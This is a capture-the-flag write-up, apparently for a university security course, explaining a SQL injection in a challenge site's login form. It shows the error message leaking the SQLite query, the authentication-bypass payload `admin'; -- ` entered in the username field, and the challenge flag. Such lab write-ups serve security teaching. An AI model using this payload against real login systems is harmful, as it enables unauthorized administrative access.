# Challenge `I will take care of this site` writeup

## Vulnerability
- The website is vulnerable to **SQL Injection (first-order injection)**, because the backend does not sanitize user input before including it directly in SQL queries.

## Where
- The vulnerability appears in the login page, specifically in the username field, where user-controlled input is concatenated directly into a SQL `SELECT` query without any validation or sanitization.

## Impact
- The vulnerability allows unauthorized users to log in as the admin, bypassing authentication entirely.
- This grants full administrative privileges and access to all sensitive information associated with the admin account.

## NOTE
- The flag obtained during exploitation was:
```
SSof{SQLi_on_SELECT_allows_you_to_become_an_administrator}
```

## Steps to reproduce
1. Open a browser and navigate to the URL: `http://ssof2526.challenges.cwte.me:25261`

2. Identify inputs that are potentially vulnerable to SQL injection by inserting a single quote `'` into the available fields and submitting the form.

3. Insert `'` in the `username` field of the login page, and input any non-empty password.

4. Then, an error will be triggered:
```
(sqlite3.OperationalError) unrecognized token: "ca978112ca1bbdcafac231b39a23dc4da786eff8147c4e72b9807785afee48bb" [SQL: SELECT id, username, password, bio, age, jackpot_val FROM user WHERE username = ''' AND password = 'ca978112ca1bbdcafac231b39a23dc4da786eff8147c4e72b9807785afee48bb'] (Background on this error at: https://sqlalche.me/e/14/e3q8)
```
From which, we can learn, some system's properties, such as:
- The database is `SQLite3`.
- The exact SQL query structure, where we can see that the `user` table contains the columns `id`, `username`, `password`, `bio`, `age`, and `jackpot_val`.
```
SELECT id, username, password, bio, age, jackpot_val 
FROM user 
WHERE username = ''' 
    AND password = 'ca978112ca1bbdcafac231b39a23dc4da786eff8147c4e72b9807785afee48bb'
```
- The user input is inserted into the SQL query unsanitized, becoming an entry point to the injection attack.

5. In order to exploit the vulnerability, insert the following payload in the `username` field:
``` 
admin'; -- 
```
Always ensuring that there is a whitespace after the `--` comment,and that we are using any non-empty password, for example `a`.

This will transform the SQL query into:
```
SELECT id, username, password, bio, age, jackpot_val 
FROM user 
WHERE username = 'admin'; -- ' 
    AND password = 'ca978112ca1bbdcafac231b39a23dc4da786eff8147c4e72b9807785afee48bb'
```
This payload will allow us to authenticate as `admin` username, because it closes the username string and comments out the remaining part of the query, making the password check irrelevant and fully bypassing authentication.

6. Click `Submit` the page will successfully log in, and in the upper-right corner of the website, will appears `profile(admin)`, confirming that the authentication bypass worked.

Clicking this field opens the admin's profile page, where we can view sensitive information such as the admin's age, jackpot tokens, and stored inside the textbox of the `bio`'s field, the flag.


 